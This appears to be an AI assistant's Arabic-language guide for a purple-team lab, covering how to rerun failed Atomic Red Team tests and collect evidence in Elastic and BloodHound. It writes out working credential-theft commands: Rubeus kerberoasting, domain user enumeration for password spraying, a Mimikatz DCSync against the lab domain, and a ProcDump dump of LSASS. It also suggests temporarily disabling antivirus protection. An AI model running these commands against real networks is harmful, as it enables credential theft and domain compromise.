حسناً، لنبدأ التصحيح. الهدف الآن هو تحويل الاختبارات الفاشلة إلى **نتائج قابلة للإثبات**، أو توثيق سبب الفشل بدليل قاطع. سنعمل على شكل مجموعات، وليس خطوة واحدة في كل مرة.

### المجموعة 1: إصلاح Kerberoasting (T1558.003)

**المشكلة:** `Invoke-Kerberoast` تم حظره بواسطة Antivirus، والأحداث في Elastic قد تكون طبيعية.

**الحل:** استخدم **Rubeus** بدلاً من `Invoke-Kerberoast`. Rubeus أداة مكتوبة بـ C# وغالباً لا يتم حظرها بنفس طريقة السكربتات.

**الخطوات:**
1. على **CLIENT01**، افتح PowerShell كمسؤول.
2. اذهب إلى مجلد Atomic Red Team حيث توجد الأدوات، أو ابحث عن `Rubeus.exe`:
   ```powershell
   Get-ChildItem -Path C:\AtomicRedTeam -Recurse -Filter "Rubeus.exe" | Select-Object FullName
   ```
3. إذا وجدت Rubeus، انتقل إلى مجلده ونفّذ:
   ```powershell
   .\Rubeus.exe kerberoast /outfile:kerberoast_hashes.txt
   ```
   **ملاحظة:** إذا لم تجد Rubeus، يمكنك تحميله من GitHub (لكن قد تحتاج لتعطيل الحماية مؤقتاً للتحميل فقط، وليس للتشغيل).
4. **التحقق من النجاح:** يجب أن ترى رسائل مثل `[*] Hash written to kerberoast_hashes.txt` أو `[*] Roasted hashes written to : ...` . هذا دليل على نجاح الهجوم.
5. **التوثيق:** التقط سكرين شوت لشاشة PowerShell التي تظهر كتابة الهاشات إلى الملف.

**التحقق في Elastic:**
- بعد التنفيذ، ابحث في Elastic عن `event.code : 4769` **مع تحديد الوقت الدقيق** (آخر 5 دقائق مثلاً) و `host.name : "dc01"`.
- إذا ظهرت أحداث جديدة **بعد وقت التنفيذ**، فهذا دليل أقوى.

---

### المجموعة 2: إصلاح Password Spraying (T1110.003)

**المشكلة:** ملف `users.txt` غير موجود، والاختبار انتهى بـ Exit Code 2.

**الحل:** أنشئ ملف `users.txt` يدوياً، ثم أعد تنفيذ الاختبار.

**الخطوات:**
1. على **CLIENT01**، افتح PowerShell كمسؤول.
2. أنشئ ملف المستخدمين في المسار الذي يطلبه الاختبار (`%temp%\users.txt`):
   ```powershell
   $users = @("user1", "user2", "user3", "admin1", "admin2", "Guest")
   $users | Out-File -FilePath "$env:TEMP\users.txt" -Encoding ASCII
   ```
   **ملاحظة:** استخدم أسماء مستخدمين حقيقية من دومينك (من BadBlood). يمكنك الحصول على قائمة بالمستخدمين عبر:
   ```powershell
   net user /domain | Select-String -Pattern "^\s*\S+\s+\S+" | ForEach-Object { ($_ -split '\s+')[0] } | Select-Object -First 10 | Out-File "$env:TEMP\users.txt" -Encoding ASCII
   ```
3. تحقق من وجود الملف:
   ```powershell
   Get-Content "$env:TEMP\users.txt"
   ```
4. أعد تنفيذ الاختبار:
   ```powershell
   Invoke-AtomicTest T1110.003 -TestNumbers 1
   ```
5. **التحقق من النجاح:** يجب أن ترى رسائل مثل `[*] username:password` إذا نجح أي تسجيل دخول، أو نقاط `.` إذا فشلت المحاولات . حتى لو فشلت كل المحاولات، **الاختبار نفسه يكون قد نُفّذ بنجاح** (لأنه حاول فعلاً).
6. **التوثيق:** التقط سكرين شوت لشاشة PowerShell التي تظهر تنفيذ الاختبار (وليس خطأ "file not found").

**التحقق في Elastic:**
- ابحث عن `event.code : 4625` **مع تحديد الوقت الدقيق** (آخر 5 دقائق) و `host.name : "dc01"`.
- يجب أن تظهر أحداث جديدة **بعد وقت التنفيذ**.

---

### المجموعة 3: فهم DCSync و LSASS (لماذا فشلا؟)

**المشكلة:** `Access is denied` بدون دليل على السبب.

**الحل:** نفّذ الاختبارات يدوياً لمعرفة السبب الدقيق، ووثّق ذلك.

**DCSync (T1003.006):**
1. على **CLIENT01**، افتح PowerShell كمسؤول.
2. جرّب تنفيذ DCSync يدوياً باستخدام **Impacket** (إذا كان مثبتاً) أو **Mimikatz**:
   ```powershell
   # إذا كان Mimikatz موجوداً:
   .\mimikatz.exe "lsadump::dcsync /domain:spr320.test /user:Administrator" exit
   ```
3. **النتيجة المتوقعة:** إذا ظهر `Access is denied` أو `ERROR_ACCESS_DENIED`، فهذا يعني أن الحساب الحالي (Labuser) **لا يملك صلاحيات Replicating Directory Changes** .
4. **التوثيق:** التقط سكرين شوت لرسالة الخطأ الدقيقة. هذا يثبت أن الفشل سببه **عدم كفاية الصلاحيات**، وليس خطأ في الأداة.

**LSASS Memory (T1003.001):**
1. على **CLIENT01**، افتح PowerShell كمسؤول.
2. جرّب إنشاء dump لـ LSASS يدوياً باستخدام **ProcDump** (إذا كان متاحاً):
   ```powershell
   procdump.exe -ma lsass.exe C:\Temp\lsass.dmp
   ```
3. **النتيجة المتوقعة:** إذا ظهر `Access is denied`، فهذا يعني أن **LSA Protection (RunAsPPL)** أو **Credential Guard** يمنع الوصول .
4. **للتحقق من LSA Protection:** افحص الريجستري:
   ```powershell
   Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa" -Name "RunAsPPL"
   ```
   إذا كانت القيمة `1`، فهذا دليل على أن LSA Protection مفعّل .
5. **التوثيق:** التقط سكرين شوت لرسالة الخطأ **وقيمة RunAsPPL**.

---

### المجموعة 4: BloodHound (التحقق من Attack Path)

**المشكلة:** لا يوجد دليل واضح على `GenericAll` من GUEST إلى Domain Admins.

**الحل:** في BloodHound، انقر على العلاقة (السهم) بين GUEST و Domain Admins، واقرأ نوع العلاقة بالضبط.

**الخطوات:**
1. افتح BloodHound CE.
2. ابحث عن `GUEST@SPR320.TEST` و `DOMAIN ADMINS@SPR320.TEST`.
3. إذا كان هناك خط بينهما، **انقر على الخط** (وليس على العقدة).
4. ستظهر نافذة تفاصيل العلاقة. اقرأ:
   - **Relationship Type:** هل هو `GenericAll`؟ `WriteOwner`؟ `MemberOf`؟
   - **Direction:** من GUEST إلى Domain Admins أم العكس؟
5. **التوثيق:** التقط سكرين شوت لنافذة التفاصيل هذه. إذا لم تكن العلاقة `GenericAll`، فصحّح التقرير ليقول ما هي العلاقة الفعلية.

---

### المجموعة 5: الحملة (Campaign) و CTI

**المشكلة:** `APT29 (G0016)` هو Group وليس Campaign.

**الحل:** اختر حملة حقيقية من صفحة MITRE ATT&CK Campaigns، مثل **C0004 (CostaRicto)** أو **C0024 (SolarWinds Compromise)**.

**الخطوات:**
1. اذهب إلى `https://attack.mitre.org/campaigns/`.
2. اختر حملة (مثلاً **C0004**).
3. اقرأ التقنيات المستخدمة فيها.
4. نفّذ 2-3 تقنيات من الحملة باستخدام Atomic Red Team (مثل `T1053.005` Scheduled Task، أو `T1046` Network Service Discovery).
5. **التوثيق:** التقط سكرين شوت لصفحة الحملة في MITRE، وسكرين شوت لتنفيذ التقنيات.

---

### 📸 السكرين شوت المطلوبة (بعد إكمال المجموعات)

1. **Rubeus kerberoast** (يظهر كتابة الهاشات إلى ملف).
2. **Password Spraying** (يظهر تنفيذ الاختبار بدون خطأ "file not found").
3. **DCSync** (رسالة Access denied الدقيقة + قيمة RunAsPPL إذا أمكن).
4. **LSASS** (رسالة Access denied الدقيقة + قيمة RunAsPPL).
5. **BloodHound** (نافذة تفاصيل العلاقة بين GUEST و Domain Admins).
6. **Elastic** (استعلامات `4769` و `4625` مع تحديد الوقت الدقيق بعد التنفيذ).

---

**ابدأ بالمجموعة 1 (Rubeus) لأنها الأكثر أهمية. أخبرني بالنتيجة (نجاح أم فشل، وما هي الرسالة الدقيقة) وسننتقل للمجموعة التالية.**
